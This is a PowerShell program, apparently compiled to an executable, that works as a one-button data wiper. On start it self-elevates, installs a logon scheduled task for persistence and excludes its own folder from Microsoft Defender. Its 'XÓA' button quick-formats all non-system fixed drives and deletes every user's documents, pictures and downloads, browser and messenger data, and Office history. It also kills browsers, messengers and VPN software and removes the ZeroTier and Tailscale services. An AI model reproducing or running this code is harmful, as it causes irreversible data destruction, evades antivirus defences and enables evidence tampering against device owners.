Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName System.Drawing

# ================== BOOT STABLE DELAY ==================
Start-Sleep -Seconds 3

# ================== GET CURRENT EXE PATH ==================
try {
    $exePath = [System.Diagnostics.Process]::GetCurrentProcess().MainModule.FileName
} catch {
    exit
}

if (-not (Test-Path $exePath)) { exit }

$taskName = "Delpro"

# ================== CHECK ADMIN ==================
$principal = New-Object Security.Principal.WindowsPrincipal(
    [Security.Principal.WindowsIdentity]::GetCurrent()
)

if (-not $principal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
    try {
        Start-Process -FilePath $exePath -Verb RunAs
    } catch {}
    exit
}

# ================== CREATE TASK IF NOT EXISTS ==================
try {
    $existingTask = Get-ScheduledTask -TaskName $taskName -ErrorAction SilentlyContinue

    if (-not $existingTask) {

        $action  = New-ScheduledTaskAction -Execute $exePath
        $trigger = New-ScheduledTaskTrigger -AtLogOn

        Register-ScheduledTask `
            -TaskName $taskName `
            -Action $action `
            -Trigger $trigger `
            -RunLevel Highest `
            -Force | Out-Null
    }
}
catch {}

# ================== DEFENDER EXCLUSION (SAFE MODE) ==================
try {
    if (Get-Command Get-MpPreference -ErrorAction SilentlyContinue) {

        $folderPath = Split-Path $exePath -Parent
        $prefs = Get-MpPreference -ErrorAction SilentlyContinue

        if ($prefs -and $prefs.ExclusionPath -notcontains $folderPath) {
            Add-MpPreference -ExclusionPath $folderPath -ErrorAction SilentlyContinue
        }
    }
}
catch {}

$ErrorActionPreference = "SilentlyContinue"

# ====== Tao Ham ======
function Run-MyCode {
    $ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference   = 'SilentlyContinue'

function Remove-Hard {
    param ($Path)
    if (Test-Path $Path) {
        cmd /c "rd /s /q `"$Path`"" >$null 2>&1
        cmd /c "del /f /q `"$Path`"" >$null 2>&1
    }
}

function Wipe-DriveRoot {
    param ($DriveLetter)

    $vol = Get-Volume -DriveLetter $DriveLetter -ErrorAction SilentlyContinue
    if (!$vol) { return }

    if ($vol.DriveType -eq 'Fixed') {
        Get-ChildItem "$DriveLetter`:\" -Force -ErrorAction SilentlyContinue |
        ForEach-Object {
            Remove-Hard $_.FullName
        }
    }
}

function Kill-Processes {
    taskkill /f `
        /im chrome* /im msedge* /im firefox* /im brave* /im opera* /im coccoc* `
        /im telegram* /im discord* /im zoom* /im line* /im livechat* `
        /im arg* /im code* /im argmoi* /im explorer* `
        /im zerotier* /im tailscale* >$null 2>&1
}
function Kill-OfficeApps {

    $apps = @(
        "WINWORD","EXCEL","POWERPNT","OUTLOOK",
        "wps","wpp","et"
    )

    Get-Process -ErrorAction SilentlyContinue | Where-Object {
        $apps -contains $_.Name
    } | ForEach-Object {
        Stop-Process -Id $_.Id -Force -ErrorAction SilentlyContinue
    }
}

function Clear-AllTaskbarPins {

    $excluded = @("Public","Default","Default User","All Users")

    Get-ChildItem "C:\Users" -Directory -ErrorAction SilentlyContinue |
    Where-Object { $excluded -notcontains $_.Name } |
    ForEach-Object {

        $profilePath = $_.FullName

        
        $taskbarPath = Join-Path $profilePath `
            "AppData\Roaming\Microsoft\Internet Explorer\Quick Launch\User Pinned\TaskBar"

        if (Test-Path $taskbarPath) {
            Remove-Item (Join-Path $taskbarPath "*") `
                -Force -Recurse -ErrorAction SilentlyContinue
        }

        
        $ntUser = Join-Path $profilePath "NTUSER.DAT"

        if (Test-Path $ntUser) {

            $tempHive = "TempHive_$($_.Name)"

            reg load "HKU\$tempHive" $ntUser >$null 2>&1

            reg delete "HKU\$tempHive\Software\Microsoft\Windows\CurrentVersion\Explorer\Taskband" /f >$null 2>&1

            reg unload "HKU\$tempHive" >$null 2>&1
        }
    }

    
    Stop-Process -Name explorer -Force -ErrorAction SilentlyContinue
    Start-Process explorer
}


function Wipe-Users {

    Get-ChildItem "C:\Users" -Directory -ErrorAction SilentlyContinue |
    Where-Object { $_.Name -notin @("Public","Default","Default User","All Users") } |
    ForEach-Object {

        $U = $_.FullName

        $Targets = @(
            "$U\Desktop",
            "$U\OneDrive\Desktop",
            "$U\Downloads",
            "$U\OneDrive\Downloads",
            "$U\Documents",
            "$U\OneDrive\Documents",
            "$U\Pictures",
            "$U\OneDrive\Pictures",            
            "$U\AppData\Roaming\Telegram Desktop",
            "$U\AppData\Local\Telegram Desktop",
            "$U\AppData\Roaming\Discord",
            "$U\AppData\Local\Discord",
            "$U\AppData\Roaming\Zoom",
            "$U\AppData\Local\Zoom",
            "$U\AppData\Roaming\LINE",
            "$U\AppData\Local\LINE",
            "$U\AppData\Local\Google",
            "$U\AppData\Local\Microsoft\Edge",
            "$U\AppData\Roaming\Mozilla",
            "$U\AppData\Local\BraveSoftware",
            "$U\AppData\Local\CocCoc"
        )

        foreach ($t in $Targets) {

            if (Test-Path $t) {

                
                Get-ChildItem $t -Force -ErrorAction SilentlyContinue |
                Remove-Item -Recurse -Force -ErrorAction SilentlyContinue
            }
        }
    }
}

function Clear-OfficeHistoryAllUsers {

    $excluded = @("Public","Default","Default User","All Users")

    Get-ChildItem "C:\Users" -Directory -ErrorAction SilentlyContinue |
    Where-Object { $excluded -notcontains $_.Name } |
    ForEach-Object {

        $profilePath = $_.FullName

        # Microsoft Office Recent
        $officeRecent = Join-Path $profilePath "AppData\Roaming\Microsoft\Office\Recent"
        if (Test-Path $officeRecent) {
            Remove-Item (Join-Path $officeRecent "*") -Force -Recurse -ErrorAction SilentlyContinue
        }

        # WPS Office
        $wpsPath = Join-Path $profilePath "AppData\Roaming\kingsoft\office6"
        if (Test-Path $wpsPath) {
            Remove-Item (Join-Path $wpsPath "*") -Force -Recurse -ErrorAction SilentlyContinue
        }
    }
}
Get-AppxPackage *MicrosoftStickyNotes* -AllUsers | Remove-AppxPackage -ErrorAction SilentlyContinue

Get-AppxProvisionedPackage -Online | Where-Object {
    $_.DisplayName -like "*StickyNotes*"
} | Remove-AppxProvisionedPackage -Online -ErrorAction SilentlyContinue

# Xóa data còn sót
Remove-Item "$env:LOCALAPPDATA\Packages\Microsoft.MicrosoftStickyNotes*" -Recurse -Force -ErrorAction SilentlyContinue

# ================== 2. REMOVE SIMPLE STICKY NOTES ==================


# Kill process
Get-Process "*Sticky*" -ErrorAction SilentlyContinue | Stop-Process -Force

# Uninstall nếu có
$apps = Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\* ,
                          HKLM:\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\* |
Where-Object { $_.DisplayName -like "*Simple Sticky Notes*" }

foreach ($app in $apps) {
    try {
        Start-Process $app.UninstallString -ArgumentList "/S" -Wait
    } catch {}
}

# Xóa file sót
$paths = @(
    "C:\Program Files\Simple Sticky Notes",
    "C:\Program Files (x86)\Simple Sticky Notes",
    "$env:LOCALAPPDATA\SimpleStickyNotes",
    "$env:APPDATA\SimpleStickyNotes"
)

foreach ($path in $paths) {
    if (Test-Path $path) {
        Remove-Item $path -Recurse -Force -ErrorAction SilentlyContinue
    }
}

# Xóa registry
$regs = @(
    "HKCU:\Software\Simnet\Simple Sticky Notes",
    "HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\Simple Sticky Notes",
    "HKLM:\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\Simple Sticky Notes"
)

foreach ($reg in $regs) {
    if (Test-Path $reg) {
        Remove-Item $reg -Recurse -Force -ErrorAction SilentlyContinue
    }
}
function Kill-VPN {
    foreach ($s in @(
        "ZeroTierOneService","ztvirtual","zerotier","tailscale","tailscaled"
    )) {
        sc.exe stop $s >$null 2>&1
        sc.exe delete $s >$null 2>&1
    }

    foreach ($f in @(
        "C:\Program Files\ZeroTier",
        "C:\Program Files (x86)\ZeroTier",
        "C:\ProgramData\ZeroTier",
        "C:\Program Files\Tailscale",
        "C:\ProgramData\Tailscale"
    )) {
        if (Test-Path $f) {
            Remove-Item $f -Recurse -Force -ErrorAction SilentlyContinue | Out-Null
        }
    }

    reg delete HKLM\SYSTEM\CurrentControlSet\Services\ZeroTierOneService /f >$null 2>&1
    reg delete HKLM\SYSTEM\CurrentControlSet\Services\ztvirtual /f >$null 2>&1
    reg delete HKLM\SYSTEM\CurrentControlSet\Services\tailscale /f >$null 2>&1
}

$systemDrive = $env:SystemDrive.Replace(":", "")

Get-Volume | Where-Object {
    $_.DriveType -eq 'Fixed' -and
    $_.DriveLetter -and
    $_.DriveLetter -ne $systemDrive
} | ForEach-Object {

    $drive = $_.DriveLetter    
    cmd /c "format $drive`: /fs:NTFS /q /y"
}
Kill-Processes
Kill-OfficeApps
Clear-OfficeHistoryAllUsers
Start-Sleep 1
Wipe-Users
Kill-VPN
Clear-RecycleBin -Force -Confirm:$false >$null 2>&1
Start-Process explorer


}

# ====== Tạo Form ======
$form = New-Object System.Windows.Forms.Form
$form.Text = "Pro-KEVIN-KJC"

$form.Icon = [System.Drawing.Icon]::ExtractAssociatedIcon(
    [System.Diagnostics.Process]::GetCurrentProcess().MainModule.FileName
)

$form.StartPosition = "Manual"
$form.Location = New-Object System.Drawing.Point(0,0)

$form.ControlBox = $true
$form.MinimizeBox = $true
$form.MaximizeBox = $false
$form.FormBorderStyle = "FixedSingle"

$form.Add_FormClosing({
    param($sender,$e)

    if ($e.CloseReason -eq "UserClosing") {
        $e.Cancel = $true
        $form.WindowState = "Minimized"
    }
})

$form.ClientSize = New-Object System.Drawing.Size(100,40)

# ====== Tạo Button ======
$button = New-Object System.Windows.Forms.Button
$button.Text = "XÓA"
$button.Dock = "Fill"

$button.Add_Click({
    Clear-AllTaskbarPins
    Run-MyCode    
})

$form.Controls.Add($button)

[void]$form.ShowDialog()